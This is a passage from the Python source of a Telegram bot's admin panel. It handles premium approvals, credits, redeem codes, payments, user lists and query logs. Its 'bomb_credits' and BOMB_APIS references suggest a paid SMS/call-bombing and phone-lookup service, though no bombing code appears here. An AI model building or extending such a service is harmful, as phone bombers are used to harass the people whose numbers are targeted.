    if not await enforce_force_join_callback(q, context): return
    await q.answer("📋 Long-press to copy")
    try:
        bot_info = await context.bot.get_me()
        bot_username = bot_info.username
    except:
        bot_username = "YourBot"
    ref_link = f"https://t.me/{bot_username}?start=ref_{uid}"
    await q.message.reply_text(f"🔗 **Your Referral Link**\n\n`{ref_link}`", parse_mode="Markdown")

# ==================== PREMIUM PENDING ====================
async def premium_pending_view(q, page=0):
    pp = load_premium_pending()
    if not pp:
        await q.edit_message_text("📭 **No pending premium users.**", reply_markup=get_back_keyboard()); return
    ul = list(pp.items()); PER_PAGE = 8
    total = max(1, (len(ul) + PER_PAGE - 1) // PER_PAGE)
    if page >= total: page = total - 1
    if page < 0: page = 0
    s_idx = page * PER_PAGE; e_idx = s_idx + PER_PAGE; pg = ul[s_idx:e_idx]
    kb = []
    for uid_str, info in pg:
        name = info.get("full_name", "Unknown"); uname = info.get("username", "N/A")
        kb.append([InlineKeyboardButton(f"👤 {name} (@{uname})", callback_data=f"pp_user:{uid_str}")])
    nav = []
    if page > 0: nav.append(InlineKeyboardButton("⬅️ Prev", callback_data=f"pp_page:{page-1}"))
    nav.append(InlineKeyboardButton(f"📄 {page+1}/{total}", callback_data="admin_noop"))
    if page < total - 1: nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"pp_page:{page+1}"))
    kb.append(nav)
    kb.append([InlineKeyboardButton("🔄 Refresh", callback_data="admin_premium_pending")])
    kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
    await q.edit_message_text(
        f"⭐ **PREMIUM PENDING USERS**\n━━━━━━━━━━━━━━━━━━━━━━\n"
        f"📊 Total: `{len(pp)}` | Page `{page+1}/{total}`\n\n👇 **Click a user to manage:**",
        parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))

async def premium_user_view(q, target_uid):
    pp = load_premium_pending(); info = pp.get(str(target_uid))
    if not info:
        await q.edit_message_text("❌ User no longer pending.", reply_markup=get_back_keyboard()); return
    user = info.get("full_name", "Unknown"); uname = info.get("username", "N/A")
    req_time = to_ist_str(info.get("requested_at", ""))
    kb = [
        [InlineKeyboardButton("💬 Open DM", url=f"tg://user?id={target_uid}")],
        [InlineKeyboardButton("📅 1 Month", callback_data=f"pp_app:{target_uid}:30"), InlineKeyboardButton("📅 2 Months", callback_data=f"pp_app:{target_uid}:60")],
        [InlineKeyboardButton("📅 3 Months", callback_data=f"pp_app:{target_uid}:90"), InlineKeyboardButton("📅 6 Months", callback_data=f"pp_app:{target_uid}:180")],
        [InlineKeyboardButton("📅 1 Year", callback_data=f"pp_app:{target_uid}:365"), InlineKeyboardButton("📅 2 Years", callback_data=f"pp_app:{target_uid}:730")],
        [InlineKeyboardButton("♾️ Permanent", callback_data=f"pp_app:{target_uid}:0")],
        [InlineKeyboardButton("❌ Reject", callback_data=f"pp_rej:{target_uid}")],
        [InlineKeyboardButton("🔙 Back", callback_data="admin_premium_pending")]
    ]
    await q.edit_message_text(
        f"⭐ **PREMIUM USER DETAILS**\n━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 **Name:** {user}\n🆔 **TG ID:** `{target_uid}`\n🌐 **Username:** @{uname}\n"
        f"🕐 **Requested:** {req_time}\n\n**👇 Approve with duration or DM user:**",
        parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))

# ==================== ADMIN CALLBACK ====================
async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    uid = q.from_user.id
    if not is_admin(uid): return
    data = q.data
    if data not in ("admin_back", "admin_noop"): invalidate_menu_cache()

    if data == "admin_noop": await q.answer("ℹ️", show_alert=False); return
    if data == "admin_close":
        clear_user_pending_actions(context)
        await q.edit_message_text("🔒 Closed.")

    # Credit settings
    elif data == "admin_set_default_credits":
        cfg = load_config()
        context.user_data["admin_action"] = "set_default_credits"
        await q.edit_message_text(
            f"🎁 **DEFAULT SIGNUP CREDITS**\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Current: `{cfg.get('default_credits', 5)}` credits\n\n"
            "📌 New users will receive this many credits on first /start.\n\n"
            "Send new value (e.g. `5`):",
            parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_set_referral_credits":
        cfg = load_config()
        context.user_data["admin_action"] = "set_referral_credits"
        await q.edit_message_text(
            f"🔗 **REFERRAL CREDITS**\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Current: `{cfg.get('referral_credits', 3)}` credits\n\n"
            "📌 Referrer gets this many credits per successful referral.\n\n"
            "Send new value (e.g. `3`):",
            parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_top_referrers":
        refs = load_referrals(); users = load_all_users()
        if not refs:
            await q.edit_message_text("📭 **No referrals yet.**", reply_markup=get_back_keyboard()); return
        sorted_refs = sorted(refs.items(), key=lambda x: len(x[1]), reverse=True)[:20]
        txt = f"📊 **TOP REFERRERS**\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
        for i, (rid, rlist) in enumerate(sorted_refs, 1):
            au = users.get(rid, {})
            txt += f"**{i}.** {au.get('full_name','?')} (`{rid}`)\n   👥 Referrals: `{len(rlist)}`\n\n"
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_toggle_poweredby":
        cfg = load_config()
        cfg["powered_by_enabled"] = not cfg.get("powered_by_enabled", True)
        save_config(cfg); invalidate_menu_cache()
        state = "✅ ON" if cfg["powered_by_enabled"] else "🚫 OFF"
        await q.edit_message_text(
            f"✨ *Powered-By Footer:* {state}\n\n{get_admin_panel_header()}",
            parse_mode="Markdown", reply_markup=get_cached_menu())
    elif data == "admin_edit_poweredby":
        cfg = load_config()
        context.user_data["admin_action"] = "edit_poweredby"
        cur = cfg.get("powered_by", "✨ *Powered by @{owner}*")
        await q.edit_message_text(
            "✏️ *EDIT POWERED-BY TEXT*\n"
            "━━━━━━━━━━━━━━━━━━━━\n\n"
            f"Current:\n`{cur}`\n\n"
            "Placeholders: `{owner}`, `{display}`\n"
            "Send new text (or `default` to reset):",
            parse_mode="Markdown", reply_markup=get_back_keyboard())
    # REDEEM CODES
    elif data == "admin_redeem_menu":
        txt, kb = _build_redeem_menu_view()
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=kb)
    elif data == "admin_redeem_create":
        context.user_data["admin_action"] = "redeem_credits"
        context.user_data.pop("redeem_credits", None)
        context.user_data.pop("redeem_max_users", None)
        await q.edit_message_text(
            "🎁 **CREATE REDEEM CODE** — Step 1/2\n"
            "━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "💰 **How many credits should this code give?**\n\n"
            "📝 Send a number (e.g. `50`, `100`, `200`):",
            parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_redeem_delete_menu":
        codes = load_redeem_codes()
        if not codes:
            txt, kb = _build_redeem_menu_view()
            await q.edit_message_text("📭 **No codes to delete.**\n\n" + txt, parse_mode="Markdown", reply_markup=kb)
            return
        txt = "🎁 **Redeem Codes — Delete**\n\n"
        txt += f"**Total:** {len(codes)}\n\n_Tap a code below to delete it:_"
        kb = []
        for code, info in codes.items():
            used = len(info.get("used_by", []))
            mx = info.get("max_users", 0)
            credits = info.get("credits", 0)
            left = max(0, mx - used)
            icon = "✅" if left > 0 else "❌"
            kb.append([InlineKeyboardButton(f"🗑️ {icon} {code} — {credits}c ({left} left)", callback_data=f"admin_redeem_del:{code}")])
        kb.append([InlineKeyboardButton("⬅️ BACK", callback_data="admin_redeem_menu")])
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("admin_redeem_del:"):
        code = data.split(":", 1)[1]
        codes = load_redeem_codes()
        if code in codes:
            codes.pop(code); save_redeem_codes(codes)
            await q.answer(f"✅ Deleted {code}", show_alert=True)
        else:
            await q.answer("❌ Code not found", show_alert=True)
        txt, kb = _build_redeem_menu_view()
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=kb)

    elif data == "admin_stats":
        ad = load_data(); tc = sum(u.get("bomb_credits",0) for u in ad.values())
        gm = load_global_mode(); gms = "🟢 ON" if gm.get("everyone_approved") else "⚪ OFF"
        pay = load_payment(); pp = load_premium_pending()
        refs = load_referrals()
        total_refs = sum(len(v) for v in refs.values())
        rc_count = len(load_redeem_codes())
        await q.edit_message_text(
            f"📊 **Stats**\n👥 Users: `{len(load_all_users())}`\n✅ Approved: `{len(load_approved())}`\n"
            f"⏳ Pending: `{len(load_pending())}`\n⭐ Premium Pending: `{len(pp)}`\n🚫 Blocked: `{len(load_blocked())}`\n"
            f"🎫 Credits: `{tc}`\n🔗 Total Referrals: `{total_refs}`\n🎟️ Redeem Codes: `{rc_count}`\n🌍 Global: **{gms}**\n💰 Payments: `{len(pay.get('methods',[]))}`\n"
            f"💎 Plans: `{len(pay.get('premium_plans',[]))}`\n📋 Logs: `{len(load_query_log())}`\n"
            f"⚙️ Custom: `{len(load_custom_buttons())}`\n💣 Bomb: `{len(BOMB_APIS) + len(load_custom_bomb_apis())}`",
            parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_usage":
        stats = load_stats()
        if not stats: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "📈 **Usage**\n\n"
        for k, v in sorted(stats.items(), key=lambda x: x[1], reverse=True): txt += f"• {LOOKUP_TO_DISPLAY.get(k,k)}: `{v}`\n"
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_recent":
        kb = [[InlineKeyboardButton("⏱️ 1h", callback_data="recent:1h"), InlineKeyboardButton("⏱️ 2h", callback_data="recent:2h")],
              [InlineKeyboardButton("📅 1d", callback_data="recent:1d"), InlineKeyboardButton("📅 7d", callback_data="recent:7d")],
              [InlineKeyboardButton("🌐 All", callback_data="recent:all")], [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text("⏰ Range:", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("recent:"):
        rk = data.split(":")[1]; ranges = {"1h": 3600, "2h": 7200, "1d": 86400, "7d": 604800, "all": 10**12}
        max_sec = ranges.get(rk, 3600); users = load_all_users(); now = now_ist(); active = []
        for us, info in users.items():
            try:
                last = datetime.fromisoformat(info.get("last_seen", ""))
                if last.tzinfo is None: last = last.replace(tzinfo=IST)
                diff = (now - last).total_seconds()
                if diff <= max_sec: active.append((info, diff))
            except: pass
        if not active: await q.edit_message_text(f"📭 None in {rk}.", reply_markup=get_back_keyboard()); return
        active.sort(key=lambda x: x[1]); txt = f"⏰ **Active ({rk})** — `{len(active)}`\n\n"
        for info, diff in active[:40]:
            d = f"{int(diff)}s" if diff < 60 else f"{int(diff//60)}m" if diff < 3600 else f"{int(diff//3600)}h" if diff < 86400 else f"{int(diff//86400)}d"
            txt += f"• {info.get('full_name','?')} (`{info.get('chat_id')}`) – {d} ago\n"
        if len(txt) > 4000:
            fd = io.BytesIO(txt.encode()); fd.name = f"active_{rk}.txt"
            await q.message.reply_document(document=fd, caption=f"⏰ Active ({rk})")
            await q.edit_message_text(f"✅ Sent `{len(active)}`.", reply_markup=get_back_keyboard())
        else: await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_all_users":
        users = sync_all_users()
        if not users: await q.edit_message_text("📭 No users.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton("👁️ Show List (In-Bot)", callback_data="admin_users_show:0")],
              [InlineKeyboardButton("📥 Download Full List (.txt)", callback_data="admin_users_download")],
              [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text(f"👥 **ALL USERS**\n━━━━━━━━━━━━━━━━━━━━━━\n\n📊 Total: `{len(users)}`\n\nChoose:", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_users_download":
        users = sync_all_users()
        if not users: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "========== ALL USERS ==========\n" + f"Generated: {now_ist().strftime('%d-%m-%Y %I:%M:%S %p IST')}\nTotal: {len(users)}\n================================\n\n"
        approved = load_approved(); pending = load_pending(); blocked = load_blocked(); admins = load_extra_admins(); data_db = load_data(); approvals = load_approvals()
        for i, (us, info) in enumerate(users.items(), 1):
            u_id = int(us)
            st = "👑 Admin" if (u_id in ADMIN_IDS or u_id in admins) else "✅ Approved" if u_id in approved else "🚫 Blocked" if u_id in blocked else "⏳ Pending" if u_id in pending else "🆕 New"
            credits = data_db.get(us, {}).get("bomb_credits", 0); a_info = approvals.get(us, {})
            exp = a_info.get("expires"); expiry = to_ist_str(exp) if exp else ("Permanent" if a_info.get("duration_days", 0) == 0 and a_info.get("approved") else "-")
            txt += (f"[{i}] {st}\n    Name: {info.get('full_name','N/A')}\n    TG ID: {u_id}\n    Username: @{info.get('username','N/A')}\n"
                    f"    Credits: {credits}\n    Expiry: {expiry}\n    Joined: {to_ist_str(info.get('first_seen',''))}\n    Last: {to_ist_str(info.get('last_seen',''))}\n{'-'*40}\n")
        fd = io.BytesIO(txt.encode('utf-8')); fd.name = f"all_users_{now_ist().strftime('%Y%m%d_%H%M')}.txt"
        await q.message.reply_document(document=fd, caption=f"👥 `{len(users)}` users", parse_mode="Markdown")
        await q.edit_message_text(f"✅ Downloaded `{len(users)}`.", reply_markup=get_back_keyboard())
    elif data.startswith("admin_users_show:"):
        page = int(data.split(":")[1]); users = sync_all_users()
        if not users: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        ul = list(users.items()); ul.sort(key=lambda x: x[1].get("first_seen", ""), reverse=True)
        PER_PAGE = 6; total = max(1, (len(ul) + PER_PAGE - 1) // PER_PAGE)
        if page >= total: page = total - 1
        if page < 0: page = 0
        s_idx = page * PER_PAGE; e_idx = s_idx + PER_PAGE; pg = ul[s_idx:e_idx]
        approved = load_approved(); pending = load_pending(); blocked = load_blocked(); admins = load_extra_admins()
        data_db = load_data(); approvals = load_approvals()
        txt = f"👥 **ALL USERS** — Page `{page+1}/{total}`\n━━━━━━━━━━━━━━━━━━━━━━\n📊 Total: `{len(users)}` | Showing `{s_idx+1}-{min(e_idx, len(ul))}`\n\n"
        for i, (us, info) in enumerate(pg, start=s_idx+1):
            u_id = int(us)
            st = "👑" if (u_id in ADMIN_IDS or u_id in admins) else "✅" if u_id in approved else "🚫" if u_id in blocked else "⏳" if u_id in pending else "🆕"
            j = to_ist_str(info.get('first_seen','')).split()[0] if info.get('first_seen') else 'N/A'
            l = to_ist_str(info.get('last_seen','')).split()[0] if info.get('last_seen') else 'N/A'
            credits = data_db.get(us, {}).get("bomb_credits", 0); a = approvals.get(us, {}); exp = a.get("expires")
            expiry_short = "♾️" if a.get("duration_days", 0) == 0 and a.get("approved") else (to_ist_str(exp).split()[0] if exp else "-")
            txt += f"**{i}.** {st} **{info.get('full_name','N/A')}**\n   🆔 `{u_id}` | 🌐 @{info.get('username','N/A')}\n   💳 `{credits}` | ⏰ `{expiry_short}` | 📅 `{j}`\n\n"
        nav = []
        if page > 0: nav.append(InlineKeyboardButton("⬅️ Prev", callback_data=f"admin_users_show:{page-1}"))
        nav.append(InlineKeyboardButton(f"📄 {page+1}/{total}", callback_data="admin_noop"))
        if page < total - 1: nav.append(InlineKeyboardButton("Next ➡️", callback_data=f"admin_users_show:{page+1}"))
        jump = []
        if total > 5:
            if page > 2: jump.append(InlineKeyboardButton("⏮️ First", callback_data="admin_users_show:0"))
            if page < total - 3: jump.append(InlineKeyboardButton("Last ⏭️", callback_data=f"admin_users_show:{total-1}"))
        kb = [nav]
        if jump: kb.append(jump)
        kb.append([InlineKeyboardButton("📥 Download Full List", callback_data="admin_users_download")])
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_query_view":
        log = load_query_log()
        if not log: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        lines = [f"📋 **LOGS** (`{len(log)}`)\n"]
        for e in log[-25:]: lines.append(f"🕐 `{to_ist_str(e['timestamp'])}`\n👤 {e['name']} (`{e['user_id']}`)\n🔍 {e['type'].upper()} | `{e['query']}`\n")
        txt = "\n".join(lines)
        if len(txt) > 4000: txt = txt[:4000] + "\n..."
        kb = [[InlineKeyboardButton("⬇️ Download", callback_data="admin_query_scope")], [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_query_scope":
        log = load_query_log()
        if not log: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = "===== QUERY LOG =====\n\n"
        for e in log: txt += f"{to_ist_str(e['timestamp'])} | {e['name']} ({e['user_id']}) | {e['type'].upper()} | {e['query']}\n"
        fd = io.BytesIO(txt.encode()); fd.name = f"query_log_{now_ist().strftime('%Y%m%d_%H%M')}.txt"
        await q.message.reply_document(document=fd, caption=f"📄 `{len(log)}` logs", parse_mode="Markdown")
        await q.edit_message_text(f"✅ Sent `{len(log)}`.", parse_mode="Markdown", reply_markup=get_back_keyboard())
    # PREMIUM
    elif data == "admin_premium_pending": await premium_pending_view(q, 0)
    elif data.startswith("pp_page:"): await premium_pending_view(q, int(data.split(":")[1]))
    elif data.startswith("pp_user:"): await premium_user_view(q, data.split(":")[1])
    elif data.startswith("pp_app:"):
        parts = data.split(":"); target_uid = int(parts[1]); days = int(parts[2])
        label = "♾️ Permanent" if days == 0 else f"{days} days"
        set_approval(target_uid, days)
        try: await context.bot.send_message(chat_id=target_uid, text=f"🎉 **ACCESS GRANTED!**\n━━━━━━━━━━━━━━━━━━━━━━\n\n✅ Your account has been approved!\n⏰ Duration: **{label}**\n\nSelect any module below to begin.", parse_mode="Markdown", reply_markup=get_keyboard(target_uid))
        except: pass
        await q.answer(f"✅ Approved {label}", show_alert=True)
        await premium_user_view(q, target_uid)
    elif data.startswith("pp_rej:"):
        target_uid = int(data.split(":")[1])
        try: await context.bot.send_message(chat_id=target_uid, text="❌ **Request Rejected**\n\nContact owner for details.", parse_mode="Markdown")
        except: pass
        remove_premium_pending(target_uid); await q.answer("❌ Rejected", show_alert=True)
        await premium_pending_view(q, 0)
    elif data == "admin_premium_users_list":
        approvals = load_approvals(); users = load_all_users()
        active = []
        for uid_str, info in approvals.items():
            if info.get("approved"):
                exp = info.get("expires")
                if exp:
                    try:
                        if now_ist() >= datetime.fromisoformat(exp): continue
                    except: continue
                active.append((uid_str, info))
        if not active:
            await q.edit_message_text("📭 No active premium users.", reply_markup=get_back_keyboard()); return
        txt = f"👑 **PREMIUM USERS** ({len(active)})\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
        for i, (uid_str, info) in enumerate(active, 1):
            au = users.get(uid_str, {}); exp = info.get("expires"); duration_days = info.get("duration_days", 0)
            if duration_days == 0 and info.get("approved"): expiry = "♾️ Permanent"
            elif exp:
                try:
                    remaining = (datetime.fromisoformat(exp) - now_ist()).days
                    expiry = f"{to_ist_str(exp).split()[0]} ({remaining}d left)"
                except: expiry = to_ist_str(exp)
            else: expiry = "-"
            name = au.get("full_name") or "Unknown"; uname = au.get("username", "N/A")
            txt += f"**{i}.** {name}\n   🆔 `{uid_str}` | 🌐 @{uname}\n   ⏰ {expiry}\n\n"
        if len(txt) > 4000:
            fd = io.BytesIO(txt.encode()); fd.name = f"premium_users_{now_ist().strftime('%Y%m%d')}.txt"
            await q.message.reply_document(document=fd, caption=f"👑 {len(active)} premium users")
            await q.edit_message_text("✅ Sent as file.", reply_markup=get_back_keyboard())
        else: await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_premium_plans":
        pay = load_payment(); plans = pay.get("premium_plans", [])
        kb = [[InlineKeyboardButton("➕ Add Plan", callback_data="admin_plan_add")],
              [InlineKeyboardButton("🗑️ Remove Plan", callback_data="admin_plan_remove")],
              [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        txt = f"💎 **PREMIUM PLANS** ({len(plans)})\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
        if plans:
            for i, p in enumerate(plans, 1): txt += f"{i}. 📅 **{p.get('label','')}** – ₹`{p.get('price','0')}`\n"
        else: txt += "_No plans added yet._"
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_plan_add":
        context.user_data["admin_action"] = "plan_add_label"
        await q.edit_message_text("💎 **ADD PLAN** – 1/3\n\nSend **label** (e.g. `1 Month`):", reply_markup=get_back_keyboard())
    elif data == "admin_plan_remove":
        pay = load_payment(); plans = pay.get("premium_plans", [])
        if not plans: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"🗑️ {p.get('label','?')}", callback_data=f"delplan:{i}")] for i, p in enumerate(plans)]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("delplan:"):
        i = int(data.split(":")[1]); pay = load_payment(); plans = pay.get("premium_plans", [])
        if 0 <= i < len(plans):
            nm = plans.pop(i).get("label", "?"); pay["premium_plans"] = plans; save_payment(pay); invalidate_menu_cache()
            await q.edit_message_text(f"🗑️ Removed `{nm}`.", reply_markup=get_back_keyboard())
    # PAYMENT
    elif data == "admin_payment_menu":
        pay = load_payment(); enabled = "✅ ON" if pay.get("enabled") else "🚫 OFF"
        cnt = len(pay.get("methods", [])); has_qr = "✅" if pay.get("qr_image_file_id") else "❌"
        kb = [[InlineKeyboardButton(f"🔘 Toggle ({enabled})", callback_data="admin_payment_toggle")],
              [InlineKeyboardButton("➕ Add Method", callback_data="admin_payment_add"), InlineKeyboardButton("📋 List", callback_data="admin_payment_list")],
              [InlineKeyboardButton("🗑️ Remove Method", callback_data="admin_payment_remove")],
              [InlineKeyboardButton("✏️ Edit Text", callback_data="admin_payment_text")],
              [InlineKeyboardButton("👁️ Preview", callback_data="admin_payment_preview")],
              [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text(f"💰 **PAYMENT MANAGER**\nStatus: **{enabled}**\nMethods: `{cnt}`\nQR: {has_qr}", parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_payment_toggle":
        pay = load_payment(); pay["enabled"] = not pay.get("enabled", False); save_payment(pay); invalidate_menu_cache()
        s = "✅ ON" if pay["enabled"] else "🚫 OFF"
        note = "\n\n💡 ON: 'I Have Paid' shows.\n💡 OFF: Only 'Contact Owner'." if pay["enabled"] else ""
        await q.edit_message_text(f"💰 Payment: **{s}**{note}", parse_mode="Markdown", reply_markup=get_cached_menu())
    elif data == "admin_payment_add":
        context.user_data["admin_action"] = "pay_add_name"
        await q.edit_message_text("💰 **ADD PAYMENT** – 1/5\n\nSend **method name**:", reply_markup=get_back_keyboard())
    elif data == "admin_payment_list":
        pay = load_payment(); methods = pay.get("methods", [])
        if not methods: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        txt = f"💰 **METHODS** ({len(methods)})\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
        for i, m in enumerate(methods, 1):
            txt += f"{i}. {m.get('emoji','💰')} **{m.get('name','')}**\n   💳 `{m.get('value','')}`\n"
            if m.get('note'): txt += f"   📝 _{m['note']}_\n"
            txt += "\n"
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_payment_remove":
        pay = load_payment(); methods = pay.get("methods", [])
        if not methods: await q.edit_message_text("📭 None.", reply_markup=get_back_keyboard()); return
        kb = [[InlineKeyboardButton(f"🗑️ {m.get('emoji','💰')} {m.get('name','')}", callback_data=f"delpay:{i}")] for i, m in enumerate(methods)]
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        await q.edit_message_text("🗑️ Select:", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("delpay:"):
        i = int(data.split(":")[1]); pay = load_payment(); methods = pay.get("methods", [])
        if 0 <= i < len(methods):
            nm = methods.pop(i).get("name", "?"); pay["methods"] = methods; save_payment(pay); invalidate_menu_cache()
            await q.edit_message_text(f"🗑️ Removed `{nm}`.", reply_markup=get_back_keyboard())
    elif data == "admin_payment_text":
        pay = load_payment(); context.user_data["admin_action"] = "pay_set_text"
        await q.edit_message_text(f"✏️ **EDIT TEXT**\n\nCurrent:\n`{pay.get('text','')}`\n\nSend new:", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_payment_preview":
        msg = build_payment_message()
        if not msg: await q.edit_message_text("📭 Disabled.", reply_markup=get_back_keyboard()); return
        await q.edit_message_text(f"👁️ **PREVIEW:**\n\n{msg}", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_autoverify":
        pv = load_payment_verify()
        av = "✅ ON" if pv.get("auto_verify_enabled", True) else "🚫 OFF"
        kb = [[InlineKeyboardButton(f"🔘 Auto-Verify: {av}", callback_data="admin_autoverify_toggle")], [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text("⚙️ **AUTO-VERIFY**\n\nUser clicks 'I Paid' → Added to Premium Pending", parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    elif data == "admin_autoverify_toggle":
        pv = load_payment_verify(); pv["auto_verify_enabled"] = not pv.get("auto_verify_enabled", True); save_payment_verify(pv)
        await q.edit_message_text(f"🔘 Auto-Verify: **{'✅ ON' if pv['auto_verify_enabled'] else '🚫 OFF'}**", parse_mode="Markdown", reply_markup=get_back_keyboard())
    # PREFIX MODES
    elif data == "admin_prefix_modes":
        modes = load_prefix_modes(); kb = []
        for lookup, mode in modes.items():
            display = LOOKUP_TO_DISPLAY.get(lookup, lookup)
            icon = "🔹" if mode == "with_91" else "🔸" if mode == "without_91" else "⚪"
            kb.append([InlineKeyboardButton(f"{icon} {display}: {mode}", callback_data=f"setprefix:{lookup}")])
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        txt = ("⚙️ **PREFIX MODES (91 Handling)**\n━━━━━━━━━━━━━━━━━━━━━━\n\n"
               "🔹 `with_91` → Auto-add 91\n🔸 `without_91` → Strip 91\n⚪ `as_is` → Pass as-is\n\n👇 Click to cycle:")
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("setprefix:"):
        lookup = data.split(":", 1)[1]; modes = load_prefix_modes(); cur = modes.get(lookup, "with_91")
        order = ["with_91", "without_91", "as_is"]
        nxt = order[(order.index(cur) + 1) % 3] if cur in order else "with_91"
        modes[lookup] = nxt; save_prefix_modes(modes)
        await q.answer(f"✅ {lookup}: {nxt}", show_alert=True)
        kb = []
        for lk, m in modes.items():
            display = LOOKUP_TO_DISPLAY.get(lk, lk)
            icon = "🔹" if m == "with_91" else "🔸" if m == "without_91" else "⚪"
            kb.append([InlineKeyboardButton(f"{icon} {display}: {m}", callback_data=f"setprefix:{lk}")])
        kb.append([InlineKeyboardButton("🔙 Return", callback_data="admin_back")])
        txt = f"⚙️ **PREFIX MODES**\n\n✅ `{lookup}` → `{nxt}`"
        await q.edit_message_text(txt, parse_mode="Markdown", reply_markup=InlineKeyboardMarkup(kb))
    # USER MGMT
    elif data == "admin_approve_duration":
        kb = [[InlineKeyboardButton("1️⃣ 1 Month", callback_data="appdur:30"), InlineKeyboardButton("2️⃣ 2 Months", callback_data="appdur:60")],
              [InlineKeyboardButton("3️⃣ 3 Months", callback_data="appdur:90"), InlineKeyboardButton("6️⃣ 6 Months", callback_data="appdur:180")],
              [InlineKeyboardButton("📅 1 Year", callback_data="appdur:365"), InlineKeyboardButton("📅 2 Years", callback_data="appdur:730")],
              [InlineKeyboardButton("♾️ Permanent", callback_data="appdur:0")],
              [InlineKeyboardButton("🔙 Return", callback_data="admin_back")]]
        await q.edit_message_text("⏰ **APPROVE WITH DURATION**", reply_markup=InlineKeyboardMarkup(kb))
    elif data.startswith("appdur:"):
        days = int(data.split(":")[1]); context.user_data["approve_duration"] = days; context.user_data["admin_action"] = "approve_with_duration"
        label = "♾️ Permanent" if days == 0 else f"{days} days"
        await q.edit_message_text(f"⏰ **{label}**\n\nSend **User ID(s)**:", reply_markup=get_back_keyboard())
    elif data == "admin_credit_all":
        context.user_data["admin_action"] = "credit_all_amount"
        cnt = len(load_all_users()); cur = get_global_credit_grant()
        await q.edit_message_text(f"💰 **CREDIT ALL**\n\n👥 Users: `{cnt}`\n📌 Current global: `{cur}`\n\nSend amount:", reply_markup=get_back_keyboard())
    elif data == "admin_reset_global_credit":
        set_global_credit_grant(0)
        await q.edit_message_text("🔄 **Global credit reset!**", parse_mode="Markdown", reply_markup=get_back_keyboard())
    elif data == "admin_find_user":
        context.user_data["admin_action"] = "find_user"
        await q.edit_message_text("🔎 Send username:", reply_markup=get_back_keyboard())
    elif data == "admin_broadcast":
        context.user_data["admin_action"] = "broadcast"
        await q.edit_message_text("📢 Send message:", reply_markup=get_back_keyboard())
    elif data == "admin_approve_menu":
        context.user_data["admin_action"] = "approve_user"
        await q.edit_message_text("✅ Send IDs:", reply_markup=get_back_keyboard())
    elif data == "admin_unapprove_menu":
        context.user_data["admin_action"] = "unapprove_user"
        await q.edit_message_text("❌ Send IDs:", reply_markup=get_back_keyboard())
    elif data == "admin_approve_all":
        gm = load_global_mode(); gm["everyone_approved"] = True; save_global_mode(gm)
        p = load_pending(); a = load_approved(); cnt = len(p)
        for u in list(p): a.add(u)
        save_approved(a); save_pending(set())
